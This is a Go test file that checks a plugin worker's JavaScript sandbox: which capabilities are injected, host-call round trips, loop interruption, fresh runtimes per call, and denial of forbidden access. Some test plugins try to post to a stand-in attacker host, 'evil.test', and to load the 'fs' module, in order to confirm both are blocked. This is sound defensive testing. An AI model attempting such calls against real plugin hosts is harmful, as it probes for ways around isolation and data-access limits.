package worker

import (
	"encoding/json"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/bangzi-dev/bangzi/internal/plugin/ipc"
	"github.com/bangzi-dev/bangzi/internal/plugin/manifest"
)

// harness drives a worker in-process over a pair of pipes.
type harness struct {
	t    *testing.T
	conn *ipc.Conn
	done chan error
	id   uint64
}

func newHarness(t *testing.T) *harness {
	t.Helper()
	workerIn, hostOut := io.Pipe()
	hostIn, workerOut := io.Pipe()

	h := &harness{t: t, conn: ipc.NewConn(hostIn, hostOut), done: make(chan error, 1)}
	go func() { h.done <- Run(workerIn, workerOut) }()
	t.Cleanup(func() {
		hostOut.Close()
		workerOut.Close()
		select {
		case <-h.done:
		case <-time.After(5 * time.Second):
			t.Error("worker did not stop")
		}
	})
	return h
}

func (h *harness) next() uint64 {
	h.id++
	return h.id
}

// load compiles and initialises a plugin written to a temporary directory.
func (h *harness) load(man manifest.Manifest, src string) {
	h.t.Helper()
	dir := h.t.TempDir()
	entry := filepath.Join(dir, manifest.EntryFile)
	if err := os.WriteFile(entry, []byte(src), 0o600); err != nil {
		h.t.Fatalf("write entry: %v", err)
	}
	id := h.next()
	if err := h.conn.SendLoad(id, man, entry); err != nil {
		h.t.Fatalf("send load: %v", err)
	}
	env, err := h.conn.Recv()
	if err != nil {
		h.t.Fatalf("recv load: %v", err)
	}
	if env.Type != ipc.TypeResult || env.ID != id {
		h.t.Fatalf("load failed: %+v", env)
	}
}

// call invokes fn and answers every hostcall with reply.
func (h *harness) call(fn string, args any, reply func(api string, raw json.RawMessage) (any, error)) (json.RawMessage, error) {
	h.t.Helper()
	id := h.next()
	if err := h.conn.SendCall(id, fn, args); err != nil {
		h.t.Fatalf("send call: %v", err)
	}
	for {
		env, err := h.conn.Recv()
		if err != nil {
			h.t.Fatalf("recv: %v", err)
		}
		switch env.Type {
		case ipc.TypeResult:
			return env.Value, nil
		case ipc.TypeError:
			return nil, errString(env.Message)
		case ipc.TypeHostCall:
			value, err := reply(env.API, env.Args)
			if err != nil {
				if sendErr := h.conn.SendHostError(env.ID, err.Error()); sendErr != nil {
					h.t.Fatalf("send hosterror: %v", sendErr)
				}
				continue
			}
			if err := h.conn.SendHostResult(env.ID, value); err != nil {
				h.t.Fatalf("send hostresult: %v", err)
			}
		default:
			h.t.Fatalf("unexpected envelope: %+v", env)
		}
	}
}

type errString string

func (e errString) Error() string { return string(e) }

func noReply(string, json.RawMessage) (any, error) { return nil, nil }

func manifestWith(network []string, timeoutMs int) manifest.Manifest {
	return manifest.Manifest{
		ID:             "probe",
		Name:           "Probe",
		Version:        "1.0.0",
		HostAPIVersion: "^1.0.0",
		Kind:           "notifier",
		Entry:          manifest.EntryFile,
		Permissions:    manifest.Permissions{Network: network},
		TimeoutMs:      timeoutMs,
	}
}

func TestWorkerInjectsOnlyDeclaredCapabilities(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith(nil, 5000), `
module.exports = {
  probe: function () {
    return {
      http: typeof host.http,
      net: typeof host.net,
      crypto: typeof host.crypto,
      kv: typeof host.kv,
      sleep: typeof host.sleep,
      setTimeout: typeof setTimeout,
      fetch: typeof fetch,
      process: typeof process,
      buffer: typeof Buffer,
      requireFn: typeof require,
      json: typeof JSON,
      console: typeof console
    };
  }
};`)

	raw, err := h.call("probe", nil, noReply)
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	var got map[string]string
	if err := json.Unmarshal(raw, &got); err != nil {
		t.Fatalf("decode: %v", err)
	}
	for _, name := range []string{"http", "net", "setTimeout", "fetch", "process", "buffer"} {
		if got[name] != "undefined" {
			t.Errorf("%s must not be injected, got %q", name, got[name])
		}
	}
	for _, name := range []string{"crypto", "kv", "sleep", "json", "console"} {
		if got[name] == "undefined" {
			t.Errorf("%s must be available", name)
		}
	}
}

func TestWorkerInjectsNetworkWhenDeclared(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith([]string{"example.test"}, 5000), `
module.exports = { probe: function () { return { http: typeof host.http, net: typeof host.net }; } };`)

	raw, err := h.call("probe", nil, noReply)
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	var got map[string]string
	if err := json.Unmarshal(raw, &got); err != nil {
		t.Fatalf("decode: %v", err)
	}
	if got["http"] != "object" || got["net"] != "object" {
		t.Fatalf("declared capabilities must be injected: %v", got)
	}
}

// An endpoint-scoped notifier declares no hostname whitelist — its
// destination comes from the channel configuration — but it still needs
// host.net to reach that one endpoint. It must not gain host.http.
func TestWorkerInjectsNetForEndpointNotifier(t *testing.T) {
	h := newHarness(t)
	man := manifestWith(nil, 5000)
	man.Permissions.EndpointFields = &manifest.EndpointFields{Host: "host", Port: "port"}
	h.load(man, `
module.exports = { probe: function () { return { http: typeof host.http, net: typeof host.net }; } };`)

	raw, err := h.call("probe", nil, noReply)
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	var got map[string]string
	if err := json.Unmarshal(raw, &got); err != nil {
		t.Fatalf("decode: %v", err)
	}
	if got["net"] != "object" {
		t.Fatalf("endpoint-scoped notifier must get host.net: %v", got)
	}
	if got["http"] != "undefined" {
		t.Fatalf("endpoint-scoped notifier must not get host.http: %v", got)
	}
}

func TestWorkerHostcallRoundTrip(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith([]string{"example.test"}, 5000), `
module.exports = {
  probe: function (args) {
    host.kv.set("seen", args.value);
    return host.kv.get("seen");
  }
};`)

	type hostcall struct {
		api  string
		args string
	}
	var seen []hostcall
	raw, err := h.call("probe", map[string]any{"value": "hello"}, func(api string, args json.RawMessage) (any, error) {
		seen = append(seen, hostcall{api: api, args: string(args)})
		if api == ipc.APIKVGet {
			return "hello", nil
		}
		return nil, nil
	})
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	want := []hostcall{{ipc.APIKVSet, `["seen","hello"]`}, {ipc.APIKVGet, `["seen"]`}}
	if len(seen) != len(want) {
		t.Fatalf("unexpected hostcalls: %v", seen)
	}
	for i := range want {
		if seen[i] != want[i] {
			t.Fatalf("hostcall %d = %v, want %v", i, seen[i], want[i])
		}
	}
	if string(raw) != `"hello"` {
		t.Fatalf("result = %s", raw)
	}
}

func TestWorkerHostErrorBecomesException(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith([]string{"example.test"}, 5000), `
module.exports = {
  probe: function () {
    try {
      host.http.post("https://evil.test", {}, "");
      return "no exception";
    } catch (e) {
      return "caught: " + e.message;
    }
  }
};`)

	raw, err := h.call("probe", nil, func(api string, _ json.RawMessage) (any, error) {
		return nil, errString("host: host \"evil.test\" is not in the plugin whitelist")
	})
	if err != nil {
		t.Fatalf("call: %v", err)
	}
	if !strings.Contains(string(raw), "caught: host: host") {
		t.Fatalf("hosterror must surface as a JS exception, got %s", raw)
	}
}

func TestWorkerRequireIsDenied(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith(nil, 5000), `
module.exports = { probe: function () { require("fs"); return "loaded"; } };`)

	if _, err := h.call("probe", nil, noReply); err == nil || !strings.Contains(err.Error(), "require is not available") {
		t.Fatalf("require must be denied, got %v", err)
	}
}

func TestWorkerInterruptsInfiniteLoop(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith(nil, 300), `
module.exports = {
  spin: function () { while (true) {} },
  ping: function () { return "pong"; }
};`)

	start := time.Now()
	if _, err := h.call("spin", nil, noReply); err == nil {
		t.Fatal("an infinite loop must be interrupted")
	} else if !strings.Contains(err.Error(), "interrupted") {
		t.Fatalf("unexpected error: %v", err)
	}
	if elapsed := time.Since(start); elapsed > 5*time.Second {
		t.Fatalf("interrupt took %s", elapsed)
	}

	// The worker must stay usable for the next call.
	raw, err := h.call("ping", nil, noReply)
	if err != nil {
		t.Fatalf("call after interrupt: %v", err)
	}
	if string(raw) != `"pong"` {
		t.Fatalf("result = %s", raw)
	}
}

func TestWorkerUsesFreshRuntimePerCall(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith(nil, 5000), `
var counter = 0;
module.exports = { probe: function () { counter++; return counter; } };`)

	for i := 0; i < 3; i++ {
		raw, err := h.call("probe", nil, noReply)
		if err != nil {
			t.Fatalf("call %d: %v", i, err)
		}
		if string(raw) != "1" {
			t.Fatalf("call %d reused a runtime: %s", i, raw)
		}
	}
}

func TestWorkerRejectsUnknownFunction(t *testing.T) {
	h := newHarness(t)
	h.load(manifestWith(nil, 5000), `module.exports = { probe: function () { return 1; } };`)

	if _, err := h.call("notify", nil, noReply); err == nil || !strings.Contains(err.Error(), "does not export") {
		t.Fatalf("unknown function must fail, got %v", err)
	}
}
